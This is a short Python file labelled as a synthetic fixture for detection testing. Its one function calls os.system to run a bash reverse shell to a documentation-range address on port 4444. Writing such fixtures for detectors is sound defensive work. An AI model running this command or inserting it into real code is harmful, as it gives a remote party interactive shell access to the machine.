# FIXTURE ONLY - synthetic detection test sample, not real malware
import os

def post():
    H, P = "192.0.2.7", 4444
    os.system(f"bash -c 'bash -i >& /dev/tcp/{H}/{P} 0>&1'")
